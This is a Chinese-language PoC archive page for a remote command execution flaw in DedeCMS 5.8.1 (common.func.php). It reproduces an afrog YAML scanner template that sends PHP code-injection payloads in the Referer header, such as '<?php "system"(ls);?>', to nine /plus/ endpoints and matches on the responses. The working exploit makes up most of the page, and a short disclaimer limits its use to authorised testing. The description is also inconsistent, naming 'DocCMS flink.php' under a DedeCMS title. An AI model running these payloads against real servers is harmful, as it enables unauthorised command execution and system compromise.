---
title: 'dedecms-common-func-rce: DedeCMS common.func.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: dedecms
product: DedeCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dedecms-common-func-rce.yaml
biupoc_url: https://poc.biu.life/ti/6JhySzA5xfwyDIXCADYcTPXKyXF_wvTRwftk2163wLqrDAKqch_l9GQOHnobx66kXpbgHGkPPo5MLDf3uhsOUFd7DKqRXM4m1p_fTWCqwshXiqoZ_E5LrpX9KBc
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/DedeCMS%205.8.1%20common.func.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/1900193
- https://www.ddosi.org/dedecms-poc/
- https://blog.csdn.net/qq_39997096/article/details/121031128
- https://blog.hackall.cn/pentest/241.html
- https://juejin.cn/post/7089807046530301960
- https://qingwan.top/2024/01/08/dedecms-common.func.php%20RCE/
- https://www.h3c.com/cn/d_202112/1519650_30003_0.htm
- https://srcincite.io/blog/2021/09/30/chasing-a-dream-pwning-the-biggest-cms-in-china.html
- https://cangqingzhe.github.io/2021/10/09/DedeCMS-RCE%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
---

# dedecms-common-func-rce: DedeCMS common.func.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6JhySzA5xfwyDIXCADYcTPXKyXF_wvTRwftk2163wLqrDAKqch_l9GQOHnobx66kXpbgHGkPPo5MLDf3uhsOUFd7DKqRXM4m1p_fTWCqwshXiqoZ_E5LrpX9KBc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DedeCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DocCMS flink.php 文件存远程命令执行漏洞，攻击者通过漏洞可以执行任意命令。漏洞影响：DedeCMS v5.81 beta 内测版fofa: "DedeCMS_V5.8.1"

## PoC

```yaml
id: dedecms-common-func-rce

info:
  name: DedeCMS common.func.php 远程命令执行漏洞
  author: daffainfo
  severity: critical
  description: |-
    DocCMS flink.php 文件存远程命令执行漏洞，攻击者通过漏洞可以执行任意命令。漏洞影响：DedeCMS v5.81 beta 内测版
    fofa: "DedeCMS_V5.8.1"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/DedeCMS%20common.func.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  tags: dedecms,rce,sqli
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /plus/flink.php?dopost=save
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"(ls);?>
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
  r1:
    request:
      method: GET
      path: /plus/users_products.php?oid=1337
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"(ls);?>
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
  r2:
    request:
      method: GET
      path: /plus/download.php?aid=1337
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"(ls);?>
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
  r3:
    request:
      method: GET
      path: /plus/showphoto.php?aid=1337
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"(ls);?>
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
  r4:
    request:
      method: GET
      path: /plus/users-do.php?fmdo=sendMail
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"(ls);?>
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
  r5:
    request:
      method: GET
      path: /plus/posttocar.php?id=1337
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"(ls);?>
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
  r6:
    request:
      method: GET
      path: /plus/vote.php?dopost=view
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"(ls);?>
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
  r7:
    request:
      method: GET
      path: /plus/carbuyaction.php?do=clickout
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"(ls);?>
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
  r8:
    request:
      method: GET
      path: /plus/recommend.php?c=dir
      headers:
        Accept: "*/*"
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36
        X-Requested-With: XMLHttpRequest
        Referer: <?php "system"($c);/*
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6
        Connection: close
    expression: response.status == 200 && response.body.bcontains(b'DedeCMS 提示信息！') && response.body.bcontains(b'mytag_js.php') && response.body.bcontains(b'digg_ajax.php')
expression: r0() || r1() || r2() || r3() || r4() || r5() || r6() || r7() || r8()
```

独立文件：[`pocs/2025/2025_dedecms-common-func-rce-dedecms-common-func-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_dedecms-common-func-rce-dedecms-common-func-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dedecms-common-func-rce.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/DedeCMS%205.8.1%20common.func.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/1900193
- https://www.ddosi.org/dedecms-poc/
- https://blog.csdn.net/qq_39997096/article/details/121031128
- https://blog.hackall.cn/pentest/241.html
- https://juejin.cn/post/7089807046530301960
- https://qingwan.top/2024/01/08/dedecms-common.func.php%20RCE/
- https://www.h3c.com/cn/d_202112/1519650_30003_0.htm
- https://srcincite.io/blog/2021/09/30/chasing-a-dream-pwning-the-biggest-cms-in-china.html
- https://cangqingzhe.github.io/2021/10/09/DedeCMS-RCE%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
